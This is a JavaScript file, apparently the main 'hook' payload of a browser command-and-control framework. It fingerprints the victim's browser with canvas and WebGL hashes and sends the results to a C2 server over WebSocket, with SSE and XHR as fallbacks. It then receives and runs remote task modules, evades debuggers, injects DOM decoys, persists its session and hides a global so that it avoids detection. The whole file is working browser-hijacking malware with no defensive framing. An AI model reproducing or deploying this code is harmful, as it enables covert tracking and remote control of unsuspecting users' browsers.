/**
 * hook.js - Full hook payload. Loaded by bootstrap.
 *
 * Orchestrates: comms init, anti-debug, checkin, heartbeat, task routing,
 * result reporting. Persists session across page loads via HookStorage.
 */

(function(G) {
  // ---- Browser fingerprint collection ----
  function collectFingerprint() {
    var n = navigator, s = typeof screen !== 'undefined' ? screen : {};
    var fp = {
      ua: n.userAgent,
      lang: n.language,
      langs: (n.languages || []).join(','),
      platform: n.platform,
      cores: n.hardwareConcurrency || 0,
      mem: n.deviceMemory || 0,
      sw: s.width || 0,
      sh: s.height || 0,
      sd: s.colorDepth || 0,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      ts: Date.now(),
      cookie: n.cookieEnabled,
      dnt: n.doNotTrack,
      url: location.href,
      ref: document.referrer,
    };

    // Canvas fingerprint hash
    try {
      var c = document.createElement('canvas');
      c.width = 200; c.height = 50;
      var ctx = c.getContext('2d');
      ctx.textBaseline = 'top';
      ctx.font = '14px Arial';
      ctx.fillStyle = '#f60';
      ctx.fillRect(125, 1, 62, 20);
      ctx.fillStyle = '#069';
      ctx.fillText('BIF.fp', 2, 15);
      var d = c.toDataURL();
      // Simple hash
      var h = 0;
      for (var i = 0; i < d.length; i++) {
        h = ((h << 5) - h) + d.charCodeAt(i);
        h = h & h;
      }
      fp.canvasHash = h >>> 0;
    } catch(_) {}

    // WebGL renderer
    try {
      var c2 = document.createElement('canvas');
      var gl = c2.getContext('webgl');
      if (gl) {
        var dbg = gl.getExtension('WEBGL_debug_renderer_info');
        if (dbg) {
          fp.glRenderer = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
          fp.glVendor = gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL);
        }
      }
    } catch(_) {}

    return fp;
  }

  // ---- Initialize ----
  if (G._$h && G._$h.channel) return;

  var config = G._$c || {};
  var c2Url = config.ws || config.u;

  if (!c2Url) return;

  var fingerprint = collectFingerprint();

  // Build c2Base (HTTP URL) and wsUrl from config
  var c2Base = c2Url;
  if (c2Base.indexOf('ws') === 0) {
    c2Base = c2Base.replace(/^ws/, 'http');
  }
  c2Base = c2Base.replace(/\/ws\/?$/, '');

  var wsUrl = c2Url;
  if (wsUrl.indexOf('http') === 0) {
    wsUrl = wsUrl.replace(/^http/, 'ws');
  }
  if (!/\/ws\/?$/.test(wsUrl)) {
    wsUrl = wsUrl.replace(/\/?$/, '/ws');
  }

  var channel = null;
  var currentChannelIdx = 0;
  var savedSession = null;

  function createChannel(idx) {
    var opts = {};
    if (savedSession) {
      opts.sessionId = savedSession.sid;
      opts.resumeToken = savedSession.resumeToken;
    }
    if (idx === 0) return new WSChannel(wsUrl, fingerprint, opts);
    if (idx === 1) return new SSEChannel(c2Base, fingerprint, opts);
    return new XHRChannel(c2Base, fingerprint, opts);
  }

  function wireChannel(ch) {
    ch.onMessage(function(msg) {
      if (!msg || !msg.type) return;

      switch (msg.type) {
        case 'config':
          var sid = msg.sid || (msg.data && msg.data.sid) || ch._sessionId;
          if (sid) {
            ModuleRunner.init(ch, sid);
            ch._sessionId = sid;
            if (G._$h) G._$h.sessionId = sid;
            try {
              HookStorage.setSessionConfig({
                sid: sid,
                resumeToken: ch._resumeToken || null,
                c2Url: c2Url,
                ts: Date.now()
              });
            } catch(_) {}
          }
          break;
        case 'task':
          if (msg.module) {
            ModuleRunner.receive(msg.module);
          }
          break;
        case 'kill':
          shutdown();
          break;
        case 'stop_module':
          if (msg.moduleId) {
            ModuleRunner.stopModule(msg.moduleId);
          }
          break;
      }
    });
  }

  function tryConnect(idx) {
    if (idx >= 3) {
      setTimeout(function() { tryConnect(0); }, 30000);
      return;
    }
    currentChannelIdx = idx;
    channel = createChannel(idx);
    wireChannel(channel);
    ModuleRunner.init(channel, null);

    channel.connect().then(function() {
      // connected successfully
    }).catch(function() {
      tryConnect(idx + 1);
    });
  }

  var debugMode = config.debug || (typeof location !== 'undefined' && location.hash === '#debug');
  if (!debugMode) {
    AntiDebug.start({
      pauseComms: function() { if (channel) channel.disconnect(); },
      clearSensitive: function() { if (channel) channel.clearSensitiveData(); },
      onDetect: function() { shutdown(); }
    });
  }

  // Inject DOM decoys
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', function() {
      DOMBlend.inject(5);
    });
  } else {
    DOMBlend.inject(5);
  }

  // Restore saved session then connect
  function boot() {
    try {
      HookStorage.init().then(function() {
        return HookStorage.getSessionConfig();
      }).then(function(cfg) {
        if (cfg && cfg.sid && cfg.resumeToken) {
          savedSession = cfg;
        }
        tryConnect(0);
      }).catch(function() {
        tryConnect(0);
      });
    } catch(_) {
      tryConnect(0);
    }
  }

  boot();

  // Shutdown / kill function
  function shutdown() {
    AntiDebug.stop();
    Jitter.cancelAll();
    ModuleRunner.stopAll();
    DOMBlend.cleanup();
    if (channel) channel.disconnect();
    try { HookStorage.destroy(); } catch(_) {}

    try {
      delete G._$c;
      delete G._$h;
    } catch(_) {
      G._$c = undefined;
      G._$h = undefined;
    }
  }

  // Expose minimal API for self-reference (non-enumerable to avoid detection)
  Object.defineProperty(G, '_$h', {
    value: {
      shutdown: shutdown,
      channel: {
        isConnected: function() { return channel ? channel.isConnected() : false; },
        send: function(data) { return channel ? channel.send(data) : Promise.reject(); },
        get _sessionId() { return channel ? channel._sessionId : null; }
      },
    },
    writable: true,
    enumerable: false,
    configurable: true
  });

})(typeof window !== 'undefined' ? window : self);
